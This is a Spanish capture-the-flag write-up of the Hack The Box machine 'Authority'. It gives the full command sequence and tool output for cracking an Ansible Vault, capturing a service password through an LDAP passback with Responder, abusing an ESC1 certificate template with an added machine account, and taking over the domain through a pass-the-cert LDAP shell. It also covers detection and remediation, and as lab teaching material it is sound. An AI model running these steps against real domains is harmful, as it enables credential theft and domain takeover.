---
title: "HTB — Authority"
date: 2026-12-17 22:30:00 -0500
categories: [Writeups, HTB]
tags: [htb, windows, active-directory, smb, ansible, ansible-vault, john, pwm, ldap-passback, responder, adcs, esc1, certipy, machineaccountquota, pass-the-cert]
logo: logo.png
image:
  path: banner.png
  alt: "Authority — Hack The Box"
description: "Un share anónimo con playbooks de Ansible guarda secretos en un Vault crackeable, la consola de PWM nos regala la contraseña de svc_ldap con un LDAP passback, y un ESC1 reservado a equipos cae creando nuestro propio equipo y autenticando el certificado por LDAPS."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box |
| SO | Windows Server 2019 (controlador de dominio) |
| Dificultad | Media |
| IP | `<IP_AUTHORITY>` |
| Técnicas | Share SMB anónimo · Ansible Vault + `ansible2john` · PWM en modo configuración · LDAP passback con Responder · ADCS ESC1 · MachineAccountQuota · Pass-the-cert por LDAPS (Schannel) |

Authority es un controlador de dominio con dos extras poco habituales: un IIS en el **80** y una aplicación web en el **8443**, que resulta ser **PWM** (un portal de autoservicio de contraseñas para LDAP) en **modo configuración**. El share **Development** se puede leer sin credenciales y contiene los playbooks de **Ansible** con los que se desplegó PWM. Sus variables están cifradas con **Ansible Vault**, pero la clave del vault es débil y cae con `ansible2john` + rockyou. Una de las variables es la contraseña de administración de PWM.

Con ella entramos al **Configuration Editor** de PWM, que guarda las credenciales de la cuenta de servicio `svc_ldap` para hablar con el directorio. Si cambiamos la URL del servidor LDAP para que apunte a nosotros y pulsamos *Test LDAP Profile*, PWM nos envía la contraseña **en texto claro** (*LDAP passback*). `svc_ldap` tiene WinRM.

Para root, `certipy` encuentra un **ESC1** en la plantilla **CorpVPN**, pero solo pueden pedirla los **Domain Computers**. Como el `MachineAccountQuota` permite a cualquier usuario crear equipos, creamos uno y pedimos un certificado a nombre de `administrator`. El DC no admite PKINIT, así que el certificado no sirve para Kerberos, pero sí para autenticarse por **LDAPS con Schannel**: desde esa shell LDAP metemos a `svc_ldap` en *Domain Admins*.

> [!note] Cadena de ataque
> nmap → DC + 80 (IIS) + 8443 (PWM) → `smbclient --no-pass` → share Development → playbooks de Ansible → `PWM/defaults/main.yml` con 3 bloques `!vault` → ansible2john + john → clave del vault → `ansible-vault decrypt` → contraseña admin de PWM → Configuration Editor → URL LDAP a `ldap://<IP_ATACANTE>:389` + Responder + *Test LDAP Profile* → `svc_ldap` en claro → evil-winrm (user) → certipy: ESC1 en CorpVPN (solo Domain Computers) → MachineAccountQuota → `impacket-addcomputer` → `certipy req -upn administrator` → `certipy auth` falla (sin PKINIT) → `certipy auth -ldap-shell` → `add_user_to_group svc_ldap "Domain Admins"` → evil-winrm (root).

## Reconocimiento

```bash
sudo nmap -p- -Pn --min-rate 1000 <IP_AUTHORITY> -oN ports.txt
```

```text
PORT      STATE SERVICE
53/tcp    open  domain
80/tcp    open  http
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
8443/tcp  open  https-alt
9389/tcp  open  adws
47001/tcp open  winrm
...
```

El resto (del 49664 al 53378) son puertos RPC dinámicos.

Es un DC de manual (DNS, Kerberos, LDAP, SMB, WinRM, ADWS) con dos puertos que no pintan nada en un DC: el **80** y, sobre todo, el **8443**. Ahí está la aplicación interesante, pero antes de ir a la web conviene mirar lo barato: SMB sin credenciales.

> [!tip] Velocidad del escaneo
> Después de lo que pasó en Jeeves, aquí usamos `--min-rate 1000` en lugar de 5000. Más lento, pero sin perder puertos.

Añadimos el dominio a `/etc/hosts`, que lo necesitaremos para ADCS:

```text
<IP_AUTHORITY> authority.htb authority.authority.htb
```

## Enumeración

### SMB anónimo

```bash
smbclient --no-pass -L //<IP_AUTHORITY>
```

```text
	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	Department Shares Disk
	Development     Disk
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share
	SYSVOL          Disk      Logon server share
```

**Development** se puede leer sin contraseña. Lo bajamos entero:

```bash
mkdir authority && cd authority
smbclient --no-pass //<IP_AUTHORITY>/Development
```

```text
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
getting file \Automation\Ansible\ADCS\... 
getting file \Automation\Ansible\LDAP\...
getting file \Automation\Ansible\PWM\ansible.cfg
getting file \Automation\Ansible\PWM\ansible_inventory
getting file \Automation\Ansible\PWM\defaults\main.yml
getting file \Automation\Ansible\PWM\templates\tomcat-users.xml.j2
...
```

Son roles de Ansible para desplegar **ADCS**, **LDAP**, **PWM** y un **SHARE**. Ya el nombre de la carpeta ADCS es una pista de hacia dónde va la escalada.

> [!warning] Baja los shares a una carpeta propia
> En la primera pasada el `mget` se hizo en el home de la Pwnbox, y el `grep -ri password .` de después devolvió cientos de líneas de ruido de la propia máquina atacante (cachés de Firefox, paquetes de Python, configs). Crear antes una carpeta para la máquina (`mkdir authority && cd authority`) y hacer el `grep` solo ahí.

### Buscando credenciales

```bash
grep -ri "password" Automation/
```

Entre los resultados hay algunas contraseñas en claro de plantillas (`tomcat-users.xml.j2`, `ansible_inventory`) que no llevaron a nada, y lo importante:

```text
./Automation/Ansible/PWM/README.md:- pwm_admin_password: pwm admin password, 'password' by default.
./Automation/Ansible/PWM/defaults/main.yml:pwm_admin_password: !vault |
./Automation/Ansible/PWM/defaults/main.yml:ldap_admin_password: !vault |
```

El archivo completo tiene tres variables cifradas con **Ansible Vault**:

```yaml
pwm_require_ssl: false

pwm_admin_login: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          32666534386435366537653136663731633138616264323230383566333966346662313161326239
          ...

pwm_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          31356338343963323063373435363261323563393235633365356134616261666433393263373736
          ...

ldap_uri: ldap://127.0.0.1/
ldap_base_dn: "DC=authority,DC=htb"
ldap_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          63303831303534303266356462373731393561313363313038376166336536666232626461653630
          ...
```

### Crackear el Ansible Vault

Un bloque `!vault` es un texto cifrado con AES256 a partir de una contraseña. Si la contraseña es débil, se crackea como cualquier hash. Copiamos el bloque de `pwm_admin_password` a un archivo, **sin la línea del nombre y sin la sangría**, para que empiece exactamente por `$ANSIBLE_VAULT`:

```bash
cat > pwm.vault << 'EOF'
$ANSIBLE_VAULT;1.1;AES256
31356338343963323063373435363261323563393235633365356134616261666433393263373736
...
EOF
```

> [!tip] Primero crea el archivo
> El primer intento falló con `FileNotFoundError: 'pwm.vault'`: `ansible2john` necesita el archivo con el bloque ya limpio.

```bash
ansible2john pwm.vault > pwm.hash
john pwm.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

```text
<VAULT_PASS>      (pwm.vault)
1g 0:00:00:09 DONE
```

### Descifrar las variables

La Pwnbox no traía `ansible-vault`, así que lo instalamos en el usuario:

```bash
pip3 install --user ansible-core
~/.local/bin/ansible-vault decrypt pwm.vault --output -
```

```text
Vault password: <VAULT_PASS>
Decryption successful
<PASS_PWM_ADMIN>
```

Los tres bloques usan la misma clave del vault, así que el resto se descifra igual creando un archivo por bloque.

## Acceso inicial: PWM y LDAP passback

### PWM en modo configuración

En `https://<IP_AUTHORITY>:8443` hay un **PWM**, una aplicación para que los usuarios cambien o recuperen su contraseña del directorio. Está en **modo configuración**, que es el modo de instalación: el *Configuration Manager* y el *Configuration Editor* **solo piden la contraseña de administración**, sin usuario. Con `<PASS_PWM_ADMIN>` entramos al *Configuration Editor*.

### La configuración de LDAP

En **LDAP → LDAP Directories → default → Connection** está cómo PWM habla con el directorio:

- **LDAP Proxy User:** `CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb`
- **LDAP Proxy Password:** *Value stored* (no se puede ver)
- **LDAP URLs:** `ldaps://authority.authority.htb:636`

La contraseña no se muestra, pero PWM la **usa**: cada vez que prueba la conexión, hace un *bind* contra la URL configurada con esas credenciales. Si la URL apunta a nosotros y usa `ldap://` (sin TLS), el *bind simple* nos llega en claro. Esto es un **LDAP passback**, el mismo truco que con impresoras y escáneres que guardan credenciales de LDAP.

### Capturar la contraseña de svc_ldap

1. En la máquina atacante, Responder escuchando (incluye un servidor LDAP falso en el 389):

   ```bash
   sudo responder -I tun0
   ```

2. En el editor, cambiar la URL `ldaps://authority.authority.htb:636` por:

   ```text
   ldap://<IP_ATACANTE>:389
   ```

3. Pulsar **Test LDAP Profile**.

```text
[LDAP] Cleartext Client   : <IP_AUTHORITY>
[LDAP] Cleartext Username : CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb
[LDAP] Cleartext Password : <PASS_SVC_LDAP>
```

Después, **Cancel** en el editor para no guardar la URL cambiada y no romper la aplicación.

### WinRM como svc_ldap

```bash
nxc winrm <IP_AUTHORITY> -u svc_ldap -p '<PASS_SVC_LDAP>'
```

```text
WINRM  <IP_AUTHORITY>  5985  AUTHORITY  [*] Windows 10 / Server 2019 Build 17763 (name:AUTHORITY) (domain:authority.htb)
WINRM  <IP_AUTHORITY>  5985  AUTHORITY  [+] authority.htb\svc_ldap:<PASS_SVC_LDAP> (Pwn3d!)
```

```bash
evil-winrm -i <IP_AUTHORITY> -u svc_ldap -p '<PASS_SVC_LDAP>'
```

La flag de user está en el escritorio de `svc_ldap`.

## Escalada de privilegios: ADCS ESC1

### Enumerar ADCS

El share ya hablaba de ADCS, así que buscamos plantillas vulnerables:

```bash
certipy-ad find -u svc_ldap@authority.htb -p '<PASS_SVC_LDAP>' -dc-ip <IP_AUTHORITY> -vulnerable -stdout
```

```text
Certificate Authorities
  0
    CA Name                             : AUTHORITY-CA
    DNS Name                            : authority.authority.htb
    ...
Certificate Templates
  0
    Template Name                       : CorpVPN
    Display Name                        : Corp VPN
    Certificate Authorities             : AUTHORITY-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Extended Key Usage                  : Encrypting File System
                                          Secure Email
                                          Client Authentication
                                          Document Signing
                                          IP security IKE intermediate
                                          IP security use
                                          KDC Authentication
    Requires Manager Approval           : False
    Authorized Signatures Required      : 0
    Permissions
      Enrollment Permissions
        Enrollment Rights               : AUTHORITY.HTB\Domain Computers
                                          AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
    [+] User Enrollable Principals      : AUTHORITY.HTB\Domain Computers
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
```

**ESC1** en **CorpVPN**: la plantilla permite *Client Authentication*, no requiere aprobación y deja que quien pide el certificado **elija el sujeto** (`EnrolleeSuppliesSubject`). Es decir, podemos pedir un certificado que diga "soy `administrator`". La pega está en *Enrollment Rights*: solo pueden pedirla **Domain Computers** (y los admins). `svc_ldap` es un usuario, no un equipo.

### MachineAccountQuota: crear nuestro propio equipo

Por defecto, en AD cualquier usuario autenticado puede unir hasta **10 equipos** al dominio (`ms-DS-MachineAccountQuota`). Si eso sigue así, nos basta con crear un equipo y usarlo para pedir el certificado:

```bash
nxc ldap <IP_AUTHORITY> -u svc_ldap -p '<PASS_SVC_LDAP>' -M maq
```

Con la cuota por encima de 0, creamos el equipo `KANT$`:

```bash
impacket-addcomputer authority.htb/svc_ldap:'<PASS_SVC_LDAP>' \
  -computer-name 'KANT$' -computer-pass '<PASS_EQUIPO>' -dc-ip <IP_AUTHORITY>
```

### Pedir el certificado como administrator

Ahora autenticados como el equipo, pedimos CorpVPN con el UPN de `administrator`:

```bash
certipy-ad req -u 'KANT$@authority.htb' -p '<PASS_EQUIPO>' -dc-ip <IP_AUTHORITY> \
  -target authority.authority.htb -ca AUTHORITY-CA -template CorpVPN \
  -upn administrator@authority.htb
```

```text
[*] Requesting certificate via RPC
[*] Request ID is 2
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@authority.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

### La sorpresa: el DC no tiene PKINIT

Lo normal sería cambiar el certificado por un TGT y el hash NT de `administrator`:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip <IP_AUTHORITY>
```

```text
[*] Certificate identities:
[*]     SAN UPN: 'administrator@authority.htb'
[*] Using principal: 'administrator@authority.htb'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
```

`KDC_ERR_PADATA_TYPE_NOSUPP` significa que el KDC **no admite PKINIT**, la extensión de Kerberos para iniciar sesión con certificado (suele pasar cuando el DC no tiene un certificado válido para *KDC Authentication*). El certificado sigue siendo válido: solo hay que usarlo por otro canal.

### Plan B: pass-the-cert por LDAPS

LDAPS admite autenticación con certificado de cliente mediante **Schannel**, sin pasar por Kerberos. Certipy lo hace directamente y nos da una shell LDAP con la identidad del certificado:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip <IP_AUTHORITY> -ldap-shell
```

Como `administrator` en LDAP, lo más directo es meter a nuestro usuario en *Domain Admins*:

```text
# add_user_to_group svc_ldap "Domain Admins"
```

Salimos y abrimos una **sesión nueva** de WinRM, para que el token incluya el grupo:

```bash
evil-winrm -i <IP_AUTHORITY> -u svc_ldap -p '<PASS_SVC_LDAP>'
```

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

Root.

## Limpieza

- Sacar a `svc_ldap` de *Domain Admins* (desde la misma `-ldap-shell` con `del_user_from_group svc_ldap "Domain Admins"`, o con `net group "Domain Admins" svc_ldap /delete /domain`).
- Borrar el equipo `KANT$` (`impacket-addcomputer ... -computer-name 'KANT$' -delete`).
- En PWM no se guardó nada: la URL de LDAP se cambió solo para la prueba y se canceló. Comprobar que sigue en `ldaps://authority.authority.htb:636`.
- El certificado emitido para `administrator` sigue siendo válido 20 años; en un pentest real hay que reportarlo para que la CA lo **revoque**.
- En la máquina atacante: borrar la carpeta del share, `pwm.vault`, `pwm.hash`, el pot de john, `administrator.pfx` y los logs de Responder.

## Lecciones aprendidas

- **Shares anónimos con infraestructura como código.** Playbooks de Ansible, Terraform o scripts de despliegue casi siempre llevan credenciales, aunque sea cifradas.
- **Ansible Vault no es más fuerte que su contraseña.** `ansible2john` + john, y `ansible-vault decrypt` (`pip install --user ansible-core` si no está).
- **Bajar los shares a una carpeta propia** antes de hacer `grep`, o el ruido de tu propia máquina tapa lo importante.
- **Apps que guardan credenciales de LDAP = passback.** Si puedes editar la URL del servidor y lanzar una prueba de conexión, apúntala a ti con `ldap://` y Responder (o `nc -lvnp 389`).
- **PWM en modo configuración** solo pide la contraseña de admin y da acceso a toda la config.
- **ESC1 restringido a equipos no es un callejón sin salida:** si el `MachineAccountQuota` es mayor que 0, crea un equipo.
- **Sin PKINIT, el certificado sigue valiendo:** `certipy auth -ldap-shell` (pass-the-cert por LDAPS/Schannel), y desde ahí añadir a un grupo, dar RBCD o cambiar contraseñas.
- **Tras cambiar grupos, sesión nueva.** El token de la sesión abierta no ve el grupo nuevo.

## Cadena de ataque

```text
nmap -p- → DC (53, 88, 389, 445, 636, 5985...) + 80 (IIS) + 8443 (PWM)
  → smbclient --no-pass -L → share Development legible sin credenciales
  → mget recursivo → Automation/Ansible/{ADCS,LDAP,PWM,SHARE}
  → PWM/defaults/main.yml → 3 bloques !vault (pwm_admin_login, pwm_admin_password, ldap_admin_password)
  → ansible2john + john rockyou → <VAULT_PASS>
  → pip install --user ansible-core → ansible-vault decrypt → <PASS_PWM_ADMIN>
  → https://:8443 → PWM Configuration Editor (solo contraseña)
  → LDAP → LDAP Directories → default → Connection: proxy user svc_ldap
  → URL ldaps://authority.authority.htb:636 → ldap://<IP_ATACANTE>:389 + responder + Test LDAP Profile
  → LDAP passback: svc_ldap : <PASS_SVC_LDAP> en claro → Cancel
  → nxc winrm Pwn3d! → evil-winrm (user)
  → certipy find -vulnerable → ESC1 en CorpVPN, enrollment solo Domain Computers
  → nxc ldap -M maq → impacket-addcomputer KANT$
  → certipy req -template CorpVPN -upn administrator@authority.htb → administrator.pfx
  → certipy auth → KDC_ERR_PADATA_TYPE_NOSUPP (sin PKINIT)
  → certipy auth -ldap-shell → add_user_to_group svc_ldap "Domain Admins"
  → evil-winrm (sesión nueva) → root
```

## Visión defensiva

- **Detección:** accesos anónimos o de invitado a shares (5140/5145) desde IP no habituales; conexiones LDAP salientes del servidor de PWM hacia IP que no son DC; cambios o pruebas en la configuración de PWM en sus logs; creación de cuentas de equipo por usuarios normales (4741) seguida de una solicitud de certificado (4886/4887) con un SAN distinto del solicitante; autenticaciones LDAPS con certificado de cliente para cuentas privilegiadas; altas en *Domain Admins* (4728).
- **Mitigación:** quitar el acceso anónimo a los shares y sacar de ellos el código de despliegue; contraseñas de vault largas y aleatorias (o un gestor de secretos); sacar PWM del modo configuración y no exponerlo; usar siempre `ldaps://` y validar el certificado del servidor; poner `ms-DS-MachineAccountQuota` a 0; corregir CorpVPN quitando `EnrolleeSuppliesSubject` o exigiendo aprobación de un responsable; configurar un certificado de KDC válido y revisar el mapeo fuerte de certificados.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| Share Development legible sin autenticación con playbooks de Ansible | Alto | Eliminar el acceso anónimo; mover el código de despliegue a un repositorio con control de acceso |
| Ansible Vault con contraseña débil | Alto | Contraseña de vault larga y aleatoria; rotar todos los secretos que contenía |
| PWM en modo configuración expuesto, protegido solo por contraseña | Crítico | Cerrar la configuración de PWM; limitar el acceso por red; contraseña de admin robusta |
| Credenciales de `svc_ldap` recuperables vía LDAP passback | Alto | Bloquear LDAP saliente desde el servidor de PWM; forzar LDAPS con validación de certificado; rotar la contraseña de `svc_ldap` |
| `svc_ldap` con acceso WinRM al DC | Medio | Quitar a las cuentas de servicio de *Remote Management Users* |
| Plantilla CorpVPN vulnerable a ESC1 | Crítico | Desactivar `EnrolleeSuppliesSubject` o exigir aprobación; limitar los permisos de inscripción |
| `ms-DS-MachineAccountQuota` mayor que 0 | Medio | Ponerlo a 0 y delegar la unión de equipos a un grupo concreto |
